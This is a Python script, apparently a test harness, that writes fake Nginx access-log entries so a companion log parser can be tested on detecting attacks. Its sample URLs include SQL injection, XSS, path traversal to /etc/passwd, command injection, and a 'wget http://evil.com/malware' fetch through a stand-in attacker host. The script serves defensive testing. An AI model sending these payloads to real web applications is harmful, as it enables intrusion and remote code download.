import time
import random
from datetime import datetime

# Файл, куда мы будем писать фейковые логи (такой же, какой читает parser.py)
LOG_FILE = "/var/log/nginx/access.log"

# Список IP-адресов злоумышленников
IPS = ["192.168.1.100", "10.0.0.55", "8.8.8.8", "185.22.13.4", "45.33.12.88", "198.7.63.1"]

# Набор атак, которые распознает наш parser.py
ATTACKS = [
    # SQL-Injection (SQLi)
    {"method": "GET", "url": "/login?user=admin'--", "status": 403},
    {"method": "GET", "url": "/product?id=1+union+select+1,2,3", "status": 200},
    
    # Cross-Site Scripting (XSS)
    {"method": "GET", "url": "/search?q=<script>alert(1)</script>", "status": 200},
    {"method": "GET", "url": "/profile?name=javascript:eval(1)", "status": 200},
    
    # Path Traversal (LFI)
    {"method": "GET", "url": "/download?file=../../../../etc/passwd", "status": 404},
    {"method": "GET", "url": "/images?path=windows/system32/cmd.exe", "status": 403},
    
    # Command Injection (RCE)
    {"method": "GET", "url": "/ping?ip=127.0.0.1;id", "status": 200},
    {"method": "GET", "url": "/ping?ip=127.0.0.1|whoami", "status": 500},
    {"method": "POST", "url": "/api/upload?cmd=wget+http://evil.com/malware", "status": 201},
    
    # Веб-сканеры
    {"method": "GET", "url": "/setup.php?scanner=nmap", "status": 404},
    {"method": "GET", "url": "/admin/config.bak?tool=sqlmap", "status": 404},
    
    # Обычный нормальный трафик (чтобы было реалистичнее)
    {"method": "GET", "url": "/", "status": 200},
    {"method": "GET", "url": "/about", "status": 200},
    {"method": "GET", "url": "/logo.png", "status": 200},
    {"method": "GET", "url": "/style.css", "status": 200},
]

def generate_log_line():
    """Генерирует одну строку в формате Nginx access.log"""
    ip = random.choice(IPS)
    time_str = datetime.now().strftime("%d/%b/%Y:%H:%M:%S +0700")
    attack = random.choice(ATTACKS)
    
    # Если это Nmap/Sqlmap, можем подставить сканер как угодно, но атака проверяется по URL
    line = f'{ip} - - [{time_str}] "{attack["method"]} {attack["url"]} HTTP/1.1" {attack["status"]} 1234 "-" "Mozilla/5.0"\n'
    return line

def run():
    print(f"[*] Запуск симуляции атак. Логи пишутся в: {LOG_FILE}")
    print("[*] Нажмите Ctrl+C для остановки...")
    
    try:
        while True:
            # Открываем файл на дозапись (append)
            with open(LOG_FILE, "a") as f:
                log_line = generate_log_line()
                f.write(log_line)
                f.flush()
                
                # Печатаем в консоль, чтобы видеть, что происходит
                print(f"[ТРАФИК] Сгенерировано: {log_line.strip()}")
            
            # Случайная пауза между запросами от 1 до 5 секунд
            time.sleep(random.uniform(1, 5))
            
    except PermissionError:
        print("[!] Ошибка: Нет прав на запись. Запустите скрипт через sudo.")
    except Exception as e:
        print(f"[!] Произошла ошибка: {e}")
    except KeyboardInterrupt:
        print("\n[*] Симуляция остановлена.")

if __name__ == "__main__":
    run()
